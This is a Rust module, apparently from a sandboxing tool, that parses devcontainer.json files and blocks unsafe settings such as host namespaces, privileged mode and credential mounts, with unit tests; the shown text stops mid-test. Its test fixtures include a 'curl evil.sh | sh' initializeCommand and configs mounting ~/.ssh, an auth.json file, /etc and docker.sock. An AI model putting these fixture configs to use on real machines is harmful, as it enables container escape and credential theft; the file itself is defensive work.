//! Step 3: Strict `.devcontainer/devcontainer.json` JSONC parser & Hardened Policy Gate.
//!
//! Aligned with DevCouncil's `EvaluateDevcontainer`:
//! - Auto-admits safe subset (`name`, `image`, `build`, `features`, `remoteEnv`,
//!   `postCreateCommand`, `workspaceFolder`, `remoteUser`, `forwardPorts`, `customizations`).
//! - Hard-blocks (`Block` regardless of `strict`): `initializeCommand`, `privileged`,
//!   `--net=host`/`--network=container:*`, `--pid=host`, `--ipc=host`/`--uts=host`/`--userns=host`,
//!   `--cap-add=ALL`/dangerous caps, `securityOpt` unconfined, `docker.sock`/`podman.sock`,
//!   all `default_protected_home_rel_paths()`, `..` mount traversal (`${localWorkspaceFolder}/../...`),
//!   and `.git` admin mounts.
//! - Under `strict == true`, blocks non-safe-subset directives (`onCreateCommand`,
//!   `updateContentCommand`, `postStartCommand`, `postAttachCommand`, `containerEnv`,
//!   `dockerComposeFile`, `service`, `workspaceMount` outside workspace, unrecognized
//!   unknown fields, and non-admitted `runArgs`/`build.options`).

use crate::isolation::policy::default_protected_home_rel_paths;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::BTreeMap;
use std::io::Read as _;
use std::path::Path;

/// Maximum `.devcontainer/devcontainer.json` file size admitted (256 KiB).
pub const MAX_DEVCONTAINER_BYTES: usize = 256 * 1024;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum FindingSeverity {
    Block,
    Warn,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct DevcontainerFinding {
    pub severity: FindingSeverity,
    pub field: String,
    pub value: String,
    pub reason: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct DevcontainerAudit {
    pub found: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub path: Option<String>,
    pub admitted: bool,
    pub findings: Vec<DevcontainerFinding>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub safe_image: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub safe_workspace_folder: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub safe_remote_user: Option<String>,
    #[serde(default)]
    pub safe_features: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(untagged)]
pub enum MountSpec {
    Str(String),
    Obj(BTreeMap<String, Value>),
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "camelCase")]
pub struct DevcontainerSpec {
    #[serde(default)]
    pub name: Option<String>,
    #[serde(default)]
    pub image: Option<String>,
    #[serde(default)]
    pub build: Option<Value>,
    #[serde(default)]
    pub docker_file: Option<String>,
    #[serde(default)]
    pub context: Option<String>,
    #[serde(default)]
    pub features: Option<BTreeMap<String, Value>>,
    #[serde(default)]
    pub remote_env: Option<BTreeMap<String, Value>>,
    #[serde(default)]
    pub container_env: Option<BTreeMap<String, Value>>,
    #[serde(default)]
    pub post_create_command: Option<Value>,
    #[serde(default)]
    pub on_create_command: Option<Value>,
    #[serde(default)]
    pub update_content_command: Option<Value>,
    #[serde(default)]
    pub post_start_command: Option<Value>,
    #[serde(default)]
    pub post_attach_command: Option<Value>,
    #[serde(default)]
    pub workspace_folder: Option<String>,
    #[serde(default)]
    pub workspace_mount: Option<String>,
    #[serde(default)]
    pub remote_user: Option<String>,
    #[serde(default)]
    pub container_user: Option<String>,
    #[serde(default)]
    pub forward_ports: Option<Vec<Value>>,
    #[serde(default)]
    pub customizations: Option<Value>,
    #[serde(default)]
    pub docker_compose_file: Option<Value>,
    #[serde(default)]
    pub service: Option<String>,
    #[serde(default)]
    pub initialize_command: Option<Value>,
    #[serde(default)]
    pub privileged: Option<bool>,
    #[serde(default)]
    pub run_args: Vec<String>,
    #[serde(default)]
    pub mounts: Vec<MountSpec>,
    #[serde(default)]
    pub cap_add: Vec<String>,
    #[serde(default)]
    pub security_opt: Vec<String>,
    #[serde(default)]
    pub network_mode: Option<String>,
    #[serde(default)]
    pub pid_mode: Option<String>,
    #[serde(flatten)]
    pub unknown_fields: BTreeMap<String, Value>,
}

/// Strips JSONC `//` line comments, `/* ... */` block comments, and trailing commas
/// while preserving string literals verbatim.
pub fn strip_jsonc(input: &str) -> Result<String, String> {
    let bytes = input.as_bytes();
    let len = bytes.len();
    let mut out = String::with_capacity(len);
    let mut i = 0;
    let mut in_string = false;
    let mut escape = false;

    while i < len {
        let b = bytes[i];
        if in_string {
            out.push(b as char);
            if escape {
                escape = false;
            } else if b == b'\\' {
                escape = true;
            } else if b == b'"' {
                in_string = false;
            }
            i += 1;
            continue;
        }

        if b == b'"' {
            in_string = true;
            out.push('"');
            i += 1;
            continue;
        }

        if b == b'/' && i + 1 < len {
            if bytes[i + 1] == b'/' {
                i += 2;
                while i < len && bytes[i] != b'\n' {
                    i += 1;
                }
                continue;
            }
            if bytes[i + 1] == b'*' {
                i += 2;
                let mut closed = false;
                while i + 1 < len {
                    if bytes[i] == b'*' && bytes[i + 1] == b'/' {
                        i += 2;
                        closed = true;
                        break;
                    }
                    i += 1;
                }
                if !closed {
                    return Err("unterminated JSONC block comment".into());
                }
                continue;
            }
        }

        out.push(b as char);
        i += 1;
    }

    let stripped_bytes = out.as_bytes();
    let mut final_out = String::with_capacity(stripped_bytes.len());
    let mut j = 0;
    in_string = false;
    escape = false;
    while j < stripped_bytes.len() {
        let b = stripped_bytes[j];
        if in_string {
            final_out.push(b as char);
            if escape {
                escape = false;
            } else if b == b'\\' {
                escape = true;
            } else if b == b'"' {
                in_string = false;
            }
            j += 1;
            continue;
        }
        if b == b'"' {
            in_string = true;
            final_out.push('"');
            j += 1;
            continue;
        }
        if b == b',' {
            let mut k = j + 1;
            while k < stripped_bytes.len() && stripped_bytes[k].is_ascii_whitespace() {
                k += 1;
            }
            if k < stripped_bytes.len() && (stripped_bytes[k] == b'}' || stripped_bytes[k] == b']')
            {
                j += 1;
                continue;
            }
        }
        final_out.push(b as char);
        j += 1;
    }

    Ok(final_out)
}

pub fn parse_devcontainer_jsonc(raw: &str) -> Result<DevcontainerSpec, String> {
    let clean = strip_jsonc(raw)?;
    serde_json::from_str::<DevcontainerSpec>(&clean)
        .map_err(|e| format!("invalid devcontainer.json: {e}"))
}

fn has_non_empty_value(val: &Option<Value>) -> bool {
    let Some(v) = val else { return false };
    match v {
        Value::Null => false,
        Value::String(s) => !s.trim().is_empty(),
        Value::Array(a) => !a.is_empty(),
        Value::Object(o) => !o.is_empty(),
        _ => true,
    }
}

fn has_path_traversal(source: &str) -> bool {
    source
        .split(['/', '\\'])
        .any(|segment| segment.trim() == "..")
}

fn extract_volume_shorthand_source(s: &str) -> Option<String> {
    if !s.contains(':') {
        return None;
    }
    let bytes = s.as_bytes();
    let split_idx = if bytes.len() >= 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':' {
        s[2..].find(':').map(|idx| idx + 2)
    } else {
        s.find(':')
    };
    split_idx.map(|idx| s[..idx].trim().to_owned())
}

fn extract_mount_source(mount: &MountSpec) -> Option<(String, Option<String>)> {
    match mount {
        MountSpec::Str(s) => {
            let mut source = None;
            let mut mtype = None;
            for part in s.split(',') {
                if let Some((k, v)) = part.split_once('=') {
                    let key = k.trim().to_ascii_lowercase();
                    let val = v.trim().to_owned();
                    if key == "source" || key == "src" {
                        source = Some(val);
                    } else if key == "type" {
                        mtype = Some(val.to_ascii_lowercase());
                    }
                }
            }
            if source.is_none() {
                source = extract_volume_shorthand_source(s);
            }
            source.map(|src| (src, mtype))
        }
        MountSpec::Obj(map) => {
            let src = map
                .get("source")
                .or_else(|| map.get("src"))
                .and_then(|v| v.as_str())
                .map(|s| s.to_owned())?;
            let mtype = map
                .get("type")
                .and_then(|v| v.as_str())
                .map(|s| s.to_ascii_lowercase());
            Some((src, mtype))
        }
    }
}

const SENSITIVE_HOST_MOUNT_PREFIXES: &[&str] = &[
    "/etc",
    "/private/etc",
    "/var/run",
    "/private/var/run",
    "/run",
    "/proc",
    "/sys",
    "/dev",
];

fn normalize_posix_slashes_only(path: &str) -> String {
    let is_abs = path.starts_with('/');
    let segments: Vec<&str> = path
        .split('/')
        .filter(|seg| !seg.is_empty() && *seg != ".")
        .collect();
    if is_abs {
        if segments.is_empty() {
            "/".to_owned()
        } else {
            format!("/{}", segments.join("/"))
        }
    } else {
        segments.join("/")
    }
}

fn normalize_posix_mount_path(path: &str) -> String {
    let replaced = path.replace('\\', "/");
    normalize_posix_slashes_only(&replaced)
}

fn is_sensitive_host_mount_path(normalized: &str) -> bool {
    if normalized == "/" {
        return true;
    }
    if !normalized.starts_with('/') {
        return false;
    }
    SENSITIVE_HOST_MOUNT_PREFIXES.iter().any(|dir| {
        normalized == *dir
            || normalized
                .strip_prefix(dir)
                .is_some_and(|rest| rest.starts_with('/'))
            || dir
                .strip_prefix(normalized)
                .is_some_and(|rest| rest.starts_with('/'))
    })
}

/// Checks a mount source for hard-blocked escapes (runtime sockets, protected credential
/// paths, `..` traversal including `${localWorkspaceFolder}/../...`, host system dirs,
/// `.git` admin dirs) and strict-mode out-of-workspace host bind mounts.
fn classify_mount_source(
    source: &str,
    mount_type: Option<&str>,
    strict: bool,
) -> Option<(FindingSeverity, &'static str)> {
    let lower = source.trim().to_ascii_lowercase();
    if lower.contains("docker.sock")
        || lower.contains("podman.sock")
        || lower.contains("containerd.sock")
    {
        return Some((
            FindingSeverity::Block,
            "container runtime socket mount enables host escape",
        ));
    }
    if has_path_traversal(&lower) {
        return Some((
            FindingSeverity::Block,
            "path traversal ('..') in mount source is hard-blocked",
        ));
    }
    let normalized = normalize_posix_mount_path(&lower);
    for rel in default_protected_home_rel_paths() {
        let rel_l = rel.to_ascii_lowercase();
        if normalized == rel_l
            || normalized.starts_with(&format!("{rel_l}/"))
            || normalized.contains(&format!("/{rel_l}"))
            || normalized.contains(&format!("~/{rel_l}"))
            || normalized.contains(&format!("}}{rel_l}"))
            || normalized.ends_with(&rel_l)
        {
            return Some((
                FindingSeverity::Block,
                "mount touches protected host credential directory",
            ));
        }
    }
    if is_sensitive_host_mount_path(&normalized) {
        return Some((
            FindingSeverity::Block,
            "mount exposes sensitive host root or runtime directory",
        ));
    }
    if mount_type == Some("volume") {
        return None;
    }
    let workspace_normalized = normalize_posix_slashes_only(&lower);
    let is_workspace_var = workspace_normalized == "${localworkspacefolder}"
        || workspace_normalized.starts_with("${localworkspacefolder}/")
        || workspace_normalized == "${containerworkspacefolder}"
        || workspace_normalized.starts_with("${containerworkspacefolder}/");
    if !is_workspace_var {
        let sev = if strict {
            FindingSeverity::Block
        } else {
            FindingSeverity::Warn
        };
        return Some((
            sev,
            "out-of-workspace host bind mount blocked by strict policy gate",
        ));
    }
    None
}

fn audit_container_flags(
    field: &str,
    args: &[String],
    strict: bool,
    findings: &mut Vec<DevcontainerFinding>,
) {
    let mut i = 0;
    while i < args.len() {
        let arg = args[i].trim();
        if arg.is_empty() {
            i += 1;
            continue;
        }
        let lower = arg.to_ascii_lowercase();

        let mut consumed_next = false;
        let flag_val = |prefixes: &[&str], idx: usize, consumed: &mut bool| -> Option<String> {
            for &p in prefixes {
                if let Some(rest) = lower.strip_prefix(&format!("{p}=")) {
                    let _ = rest;
                    return Some(arg[p.len() + 1..].to_owned());
                }
                if lower == p {
                    if let Some(next) = args.get(idx + 1) {
                        *consumed = true;
                        return Some(next.clone());
                    }
                }
            }
            None
        };

        if lower == "--privileged" || lower == "--privileged=true" || lower == "--privileged=1" {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: field.into(),
                value: arg.into(),
                reason: "privileged containers break isolation".into(),
            });
            i += 1;
            continue;
        }

        if let Some(net_val) = flag_val(&["--net", "--network"], i, &mut consumed_next) {
            let nv = net_val.trim().to_ascii_lowercase();
            if nv == "host" || nv.starts_with("container:") {
                findings.push(DevcontainerFinding {
                    severity: FindingSeverity::Block,
                    field: field.into(),
                    value: format!("{arg}={net_val}"),
                    reason: "host or sibling container network namespace bypasses egress isolation"
                        .into(),
                });
                i += if consumed_next { 2 } else { 1 };
                continue;
            }
        }

        if let Some(pid_val) = flag_val(&["--pid"], i, &mut consumed_next) {
            if pid_val.trim().eq_ignore_ascii_case("host") {
                findings.push(DevcontainerFinding {
                    severity: FindingSeverity::Block,
                    field: field.into(),
                    value: format!("--pid={pid_val}"),
                    reason: "host PID namespace exposes host processes".into(),
                });
                i += if consumed_next { 2 } else { 1 };
                continue;
            }
        }

        if let Some(ns_val) = flag_val(&["--ipc", "--uts", "--userns"], i, &mut consumed_next) {
            if ns_val.trim().eq_ignore_ascii_case("host") {
                findings.push(DevcontainerFinding {
                    severity: FindingSeverity::Block,
                    field: field.into(),
                    value: format!("{arg}={ns_val}"),
                    reason: "host namespace sharing breaks container isolation".into(),
                });
                i += if consumed_next { 2 } else { 1 };
                continue;
            }
        }

        if let Some(cap_val) = flag_val(&["--cap-add"], i, &mut consumed_next) {
            let cv = cap_val.trim().to_ascii_uppercase();
            if matches!(
                cv.as_str(),
                "ALL"
                    | "CAP_ALL"
                    | "SYS_ADMIN"
                    | "CAP_SYS_ADMIN"
                    | "SYS_PTRACE"
                    | "CAP_SYS_PTRACE"
                    | "SYS_MODULE"
                    | "CAP_SYS_MODULE"
                    | "DAC_READ_SEARCH"
                    | "CAP_DAC_READ_SEARCH"
            ) {
                findings.push(DevcontainerFinding {
                    severity: FindingSeverity::Block,
                    field: field.into(),
                    value: format!("--cap-add={cap_val}"),
                    reason: "dangerous Linux capability addition".into(),
                });
                i += if consumed_next { 2 } else { 1 };
                continue;
            }
        }

        if let Some(sec_val) = flag_val(&["--security-opt"], i, &mut consumed_next) {
            if sec_val.to_ascii_lowercase().contains("unconfined") {
                findings.push(DevcontainerFinding {
                    severity: FindingSeverity::Block,
                    field: field.into(),
                    value: format!("--security-opt={sec_val}"),
                    reason: "disables mandatory container confinement profile".into(),
                });
                i += if consumed_next { 2 } else { 1 };
                continue;
            }
        }

        if lower.starts_with("--device=") || lower == "--device" {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: field.into(),
                value: arg.into(),
                reason: "host device passthrough is blocked".into(),
            });
            i += 1;
            continue;
        }

        let attached_short_vol =
            if lower.starts_with("-v") && arg.len() > 2 && !lower.starts_with("-v=") {
                Some(arg[2..].to_owned())
            } else {
                None
            };
        let parsed_mount = if let Some(vol_val) =
            flag_val(&["-v", "--volume"], i, &mut consumed_next).or(attached_short_vol)
        {
            Some((
                vol_val.clone(),
                extract_volume_shorthand_source(&vol_val).map(|src| (src, None)),
            ))
        } else {
            flag_val(&["--mount"], i, &mut consumed_next).map(|mount_val| {
                let extracted = extract_mount_source(&MountSpec::Str(mount_val.clone()));
                (mount_val, extracted)
            })
        };
        if let Some((vol_val, extracted)) = parsed_mount {
            if let Some((source, mtype)) = extracted {
                if let Some((sev, reason)) =
                    classify_mount_source(&source, mtype.as_deref(), strict)
                {
                    findings.push(DevcontainerFinding {
                        severity: sev,
                        field: field.into(),
                        value: vol_val,
                        reason: reason.into(),
                    });
                }
            } else if strict {
                findings.push(DevcontainerFinding {
                    severity: FindingSeverity::Block,
                    field: field.into(),
                    value: vol_val,
                    reason: "unparseable container mount flag blocked in strict mode".into(),
                });
            }
            i += if consumed_next { 2 } else { 1 };
            continue;
        }

        if strict {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: field.into(),
                value: arg.into(),
                reason: "container flag outside the auto-admitted safe subset".into(),
            });
        } else {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Warn,
                field: field.into(),
                value: arg.into(),
                reason: "container flag outside the auto-admitted safe subset".into(),
            });
        }
        i += 1;
    }
}

/// Evaluates a parsed [`DevcontainerSpec`] against Waylode's Hardened Policy Gate.
pub fn evaluate_devcontainer(spec: &DevcontainerSpec, strict: bool) -> DevcontainerAudit {
    let mut findings = Vec::new();
    let strict_sev = if strict {
        FindingSeverity::Block
    } else {
        FindingSeverity::Warn
    };

    if has_non_empty_value(&spec.initialize_command) {
        findings.push(DevcontainerFinding {
            severity: FindingSeverity::Block,
            field: "initializeCommand".into(),
            value: "<present>".into(),
            reason:
                "initializeCommand executes arbitrary commands on the host before container start"
                    .into(),
        });
    }

    if spec.privileged == Some(true) {
        findings.push(DevcontainerFinding {
            severity: FindingSeverity::Block,
            field: "privileged".into(),
            value: "true".into(),
            reason: "privileged containers are forbidden".into(),
        });
    }

    if let Some(net) = &spec.network_mode {
        let nl = net.trim().to_ascii_lowercase();
        if nl == "host" || nl.starts_with("container:") {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: "networkMode".into(),
                value: net.clone(),
                reason: "host or sibling container network mode bypasses egress isolation".into(),
            });
        }
    }

    if let Some(pid) = &spec.pid_mode {
        if pid.trim().eq_ignore_ascii_case("host") {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: "pidMode".into(),
                value: pid.clone(),
                reason: "host PID namespace exposes host processes".into(),
            });
        }
    }

    for cap in &spec.cap_add {
        let up = cap.trim().to_ascii_uppercase();
        if matches!(
            up.as_str(),
            "ALL"
                | "CAP_ALL"
                | "SYS_ADMIN"
                | "CAP_SYS_ADMIN"
                | "SYS_PTRACE"
                | "CAP_SYS_PTRACE"
                | "SYS_MODULE"
                | "CAP_SYS_MODULE"
                | "DAC_READ_SEARCH"
                | "CAP_DAC_READ_SEARCH"
                | "NET_ADMIN"
        ) {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: "capAdd".into(),
                value: cap.clone(),
                reason: "elevated Linux capability is blocked".into(),
            });
        } else if !up.is_empty() {
            findings.push(DevcontainerFinding {
                severity: strict_sev,
                field: "capAdd".into(),
                value: cap.clone(),
                reason: "capAdd is outside the auto-admitted safe subset".into(),
            });
        }
    }

    for opt in &spec.security_opt {
        let low = opt.trim().to_ascii_lowercase();
        if low.contains("unconfined") {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: "securityOpt".into(),
                value: opt.clone(),
                reason: "unconfined security profile is blocked".into(),
            });
        } else if !low.is_empty() {
            findings.push(DevcontainerFinding {
                severity: strict_sev,
                field: "securityOpt".into(),
                value: opt.clone(),
                reason: "securityOpt is outside the auto-admitted safe subset".into(),
            });
        }
    }

    audit_container_flags("runArgs", &spec.run_args, strict, &mut findings);

    if let Some(build_opts) = spec
        .build
        .as_ref()
        .and_then(|b| b.get("options"))
        .and_then(|o| o.as_array())
    {
        let opts: Vec<String> = build_opts
            .iter()
            .filter_map(|v| v.as_str().map(str::to_owned))
            .collect();
        audit_container_flags("build.options", &opts, strict, &mut findings);
    }

    if let Some(wm) = &spec.workspace_mount {
        if !wm.trim().is_empty() {
            if let Some((source, mtype)) = extract_mount_source(&MountSpec::Str(wm.clone())) {
                if let Some((sev, reason)) =
                    classify_mount_source(&source, mtype.as_deref(), strict)
                {
                    findings.push(DevcontainerFinding {
                        severity: sev,
                        field: "workspaceMount".into(),
                        value: source,
                        reason: reason.into(),
                    });
                }
            }
        }
    }

    for mount in &spec.mounts {
        if let Some((source, mtype)) = extract_mount_source(mount) {
            if let Some((sev, reason)) = classify_mount_source(&source, mtype.as_deref(), strict) {
                findings.push(DevcontainerFinding {
                    severity: sev,
                    field: "mounts".into(),
                    value: source,
                    reason: reason.into(),
                });
            }
        }
    }

    if has_non_empty_value(&spec.docker_compose_file)
        || spec
            .service
            .as_deref()
            .is_some_and(|s| !s.trim().is_empty())
    {
        findings.push(DevcontainerFinding {
            severity: strict_sev,
            field: "dockerComposeFile".into(),
            value: "<present>".into(),
            reason: "dockerComposeFile/service references external compose definitions outside the safe subset".into(),
        });
    }

    for (name, val) in [
        ("onCreateCommand", &spec.on_create_command),
        ("updateContentCommand", &spec.update_content_command),
        ("postStartCommand", &spec.post_start_command),
        ("postAttachCommand", &spec.post_attach_command),
    ] {
        if has_non_empty_value(val) {
            findings.push(DevcontainerFinding {
                severity: strict_sev,
                field: name.into(),
                value: "<present>".into(),
                reason: format!("{name} is outside the auto-admitted safe subset"),
            });
        }
    }

    if spec.container_env.as_ref().is_some_and(|m| !m.is_empty()) {
        findings.push(DevcontainerFinding {
            severity: strict_sev,
            field: "containerEnv".into(),
            value: "<present>".into(),
            reason: "containerEnv is outside the auto-admitted safe subset (use remoteEnv)".into(),
        });
    }

    for key in spec.unknown_fields.keys() {
        findings.push(DevcontainerFinding {
            severity: strict_sev,
            field: key.clone(),
            value: "<unknown>".into(),
            reason: format!("unrecognized devcontainer field '{key}' is not in the safe subset"),
        });
    }

    let admitted = !findings
        .iter()
        .any(|f| f.severity == FindingSeverity::Block);

    DevcontainerAudit {
        found: true,
        path: None,
        admitted,
        findings,
        safe_image: spec.image.clone(),
        safe_workspace_folder: spec.workspace_folder.clone(),
        safe_remote_user: spec.remote_user.clone(),
        safe_features: spec
            .features
            .as_ref()
            .map(|m| m.keys().cloned().collect())
            .unwrap_or_default(),
    }
}

/// Discovers and audits `.devcontainer/devcontainer.json` or `.devcontainer.json` in `repo_root`.
pub fn audit_devcontainer_in_repo(
    repo_root: &Path,
    strict: bool,
) -> Result<DevcontainerAudit, String> {
    let candidates = [
        repo_root.join(".devcontainer").join("devcontainer.json"),
        repo_root.join(".devcontainer.json"),
    ];
    let Some(found_path) = candidates.into_iter().find(|p| p.is_file()) else {
        return Ok(DevcontainerAudit {
            found: false,
            path: None,
            admitted: true,
            findings: Vec::new(),
            safe_image: None,
            safe_workspace_folder: None,
            safe_remote_user: None,
            safe_features: Vec::new(),
        });
    };
    let file = std::fs::File::open(&found_path)
        .map_err(|e| format!("failed to open {}: {e}", found_path.display()))?;
    let mut raw = String::new();
    let bytes_read = file
        .take((MAX_DEVCONTAINER_BYTES + 1) as u64)
        .read_to_string(&mut raw)
        .map_err(|e| format!("failed to read {}: {e}", found_path.display()))?;
    if bytes_read > MAX_DEVCONTAINER_BYTES {
        return Err(format!(
            "{} exceeds maximum size of {} bytes",
            found_path.display(),
            MAX_DEVCONTAINER_BYTES
        ));
    }
    let spec = parse_devcontainer_jsonc(&raw)?;
    let mut audit = evaluate_devcontainer(&spec, strict);
    audit.path = Some(found_path.to_string_lossy().into_owned());
    Ok(audit)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn admits_safe_devcontainer_jsonc_with_comments_and_trailing_commas() {
        let jsonc = r#"{
            // Safe base image
            "name": "Rust Dev",
            "image": "mcr.microsoft.com/devcontainers/rust:1",
            /* features */
            "features": {
                "ghcr.io/devcontainers/features/node:1": {},
            },
            "remoteEnv": { "RUST_BACKTRACE": "1" },
            "postCreateCommand": "cargo --version",
        }"#;
        let spec = parse_devcontainer_jsonc(jsonc).unwrap();
        let audit = evaluate_devcontainer(&spec, true);
        assert!(audit.admitted, "findings: {:?}", audit.findings);
        assert_eq!(
            audit.safe_image.as_deref(),
            Some("mcr.microsoft.com/devcontainers/rust:1")
        );
        assert_eq!(
            audit.safe_features,
            vec!["ghcr.io/devcontainers/features/node:1"]
        );
    }

    #[test]
    fn blocks_malicious_devcontainer_attack_fixtures_traversal_and_non_safe_directives() {
        let attack_fixtures = [
            r#"{ "image": "ubuntu:24.04", "initializeCommand": "curl evil.sh | sh" }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--privileged"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--net=host"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--net", "container:other"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--pid=host"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--cap-add=ALL"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["-v", "/Users/alice/.codex/auth.json:/tmp/auth.json"] }"#,
            r#"{ "image": "ubuntu:24.04", "mounts": ["source=/var/run/docker.sock,target=/var/run/docker.sock,type=bind"] }"#,
            r#"{ "image": "ubuntu:24.04", "mounts": ["source=${localEnv:HOME}/.ssh,target=/root/.ssh,type=bind"] }"#,
            r#"{ "image": "ubuntu:24.04", "mounts": ["source=${localWorkspaceFolder}/../secrets,target=/secrets,type=bind"] }"#,
            r#"{ "image": "ubuntu:24.04", "mounts": ["source=/etc,target=/host-etc,type=bind"] }"#,
            r#"{ "image": "ubuntu:24.04", "onCreateCommand": "echo hi" }"#,
            r#"{ "image": "ubuntu:24.04", "dockerComposeFile": "docker-compose.yml" }"#,
            r#"{ "image": "ubuntu:24.04", "mysteryHook": "evil" }"#,
        ];

        for fixture in attack_fixtures {
            let spec = parse_devcontainer_jsonc(fixture).unwrap();
            let audit = evaluate_devcontainer(&spec, true);
            assert!(
                !audit.admitted,
                "malicious fixture should be blocked in strict mode: {fixture}"
            );
            assert!(audit
                .findings
                .iter()
                .any(|f| f.severity == FindingSeverity::Block));
        }
    }

    #[test]
    fn normalizes_posix_mount_paths_without_corrupting_variables() {
        assert_eq!(normalize_posix_mount_path("/"), "/");
        assert_eq!(normalize_posix_mount_path("//"), "/");
        assert_eq!(normalize_posix_mount_path("/."), "/");
        assert_eq!(normalize_posix_mount_path("/./."), "/");
        assert_eq!(normalize_posix_mount_path("\\\\"), "/");
        assert_eq!(normalize_posix_mount_path("///etc"), "/etc");
        assert_eq!(normalize_posix_mount_path("/etc/./passwd/"), "/etc/passwd");
        assert_eq!(
            normalize_posix_mount_path("\\private\\var\\run\\"),
            "/private/var/run"
        );
        assert_eq!(
            normalize_posix_mount_path("${localworkspacefolder}/./src/"),
            "${localworkspacefolder}/src"
        );
        assert_eq!(
            normalize_posix_mount_path("${containerworkspacefolder}/"),
            "${containerworkspacefolder}"
        );
    }

    #[test]
    fn hard_blocks_normalized_and_sensitive_host_mounts_even_when_non_strict() {
        let bypass_sources = [
            "//",
            "/.",
            "///etc",
            "/var",
            "/private",
            "/private/var",
            "/run",
            "/run/docker.sock",
            "/private/var/run",
            "/private/etc",
            "/proc/1",
            "/sys/fs/cgroup",
            "/dev/sda",
        ];

        for src in bypass_sources {
            let mounts_json = format!(
                r#"{{ "image": "ubuntu:24.04", "mounts": ["source={src},target=/host,type=bind"] }}"#
            );
            let mounts_spec = parse_devcontainer_jsonc(&mounts_json).unwrap();
            let mounts_audit = evaluate_devcontainer(&mounts_spec, false);
            assert!(
                !mounts_audit.admitted,
                "mounts source `{src}` must be hard-blocked when strict = false"
            );
            assert!(
                mounts_audit.findings.iter().any(|f| {
                    f.field == "mounts" && f.value == src && f.severity == FindingSeverity::Block
                }),
                "expected Block finding for mounts `{src}`, got: {:?}",
                mounts_audit.findings
            );

            let workspace_mount_json = format!(
                r#"{{ "image": "ubuntu:24.04", "workspaceMount": "source={src},target=/workspace,type=bind" }}"#
            );
            let wm_spec = parse_devcontainer_jsonc(&workspace_mount_json).unwrap();
            let wm_audit = evaluate_devcontainer(&wm_spec, false);
            assert!(
                !wm_audit.admitted,
                "workspaceMount source `{src}` must be hard-blocked when strict = false"
            );
            assert!(
                wm_audit.findings.iter().any(|f| {
                    f.field == "workspaceMount"
                        && f.value == src
                        && f.severity == FindingSeverity::Block
                }),
                "expected Block finding for workspaceMount `{src}`, got: {:?}",
                wm_audit.findings
            );

            let run_args_json =
                format!(r#"{{ "image": "ubuntu:24.04", "runArgs": ["-v", "{src}:/host"] }}"#);
            let run_args_spec = parse_devcontainer_jsonc(&run_args_json).unwrap();
            let run_args_audit = evaluate_devcontainer(&run_args_spec, false);
            assert!(
                !run_args_audit.admitted,
                "runArgs source `{src}` must be hard-blocked when strict = false"
            );
            assert!(
                run_args_audit.findings.iter().any(|f| {
                    f.field == "runArgs"
                        && f.value == format!("{src}:/host")
                        && f.severity == FindingSeverity::Block
                }),
                "expected Block finding for runArgs `{src}`, got: {:?}",
                run_args_audit.findings
            );
        }

        // End-to-end verification via audit_devcontainer_in_repo with strict = false.
        let temp_dir = tempfile::tempdir().unwrap();
        let devcontainer_dir = temp_dir.path().join(".devcontainer");
        std::fs::create_dir_all(&devcontainer_dir).unwrap();
        let mounts_entries: Vec<String> = [
            "//",
            "/.",
            "/run",
            "/private/var/run",
            "/proc/1",
            "/sys/fs/cgroup",
            "/dev/sda",
        ]
        .iter()
        .map(|src| format!(r#""source={src},target=/host,type=bind""#))
        .collect();
        let devcontainer_json = format!(
            r#"{{ "image": "ubuntu:24.04", "mounts": [{}] }}"#,
            mounts_entries.join(", ")
        );
        std::fs::write(
            devcontainer_dir.join("devcontainer.json"),
            devcontainer_json,
        )
        .unwrap();

        let repo_audit = audit_devcontainer_in_repo(temp_dir.path(), false).unwrap();
        for src in [
            "//",
            "/.",
            "/run",
            "/private/var/run",
            "/proc/1",
            "/sys/fs/cgroup",
            "/dev/sda",
        ] {
            assert!(
                repo_audit
                    .findings
                    .iter()
                    .any(|f| f.value == src && f.severity == FindingSeverity::Block),
                "expected Block finding in repo audit for `{src}`, got: {:?}",
                repo_audit.findings
            );
        }
        assert!(!repo_audit.admitted);

        // Attached Docker `-v` shorthand and Windows drive-letter credential mounts must also hard-block.
        let attached_spec =
            parse_devcontainer_jsonc(r#"{ "image": "ubuntu:24.04", "runArgs": ["-v/etc:/host"] }"#)
                .unwrap();
        let attached_audit = evaluate_devcontainer(&attached_spec, false);
        assert!(
            !attached_audit.admitted,
            "attached -v/etc:/host must be hard-blocked when strict = false: {:?}",
            attached_audit.findings
        );
        assert!(attached_audit
            .findings
            .iter()
            .any(|f| f.field == "runArgs" && f.severity == FindingSeverity::Block));

        let win_cred_spec = parse_devcontainer_jsonc(
            r#"{ "image": "ubuntu:24.04", "runArgs": ["-v", "C:\\Users\\alice\\.ssh:/root/.ssh"] }"#,
        )
        .unwrap();
        let win_cred_audit = evaluate_devcontainer(&win_cred_spec, false);
        assert!(
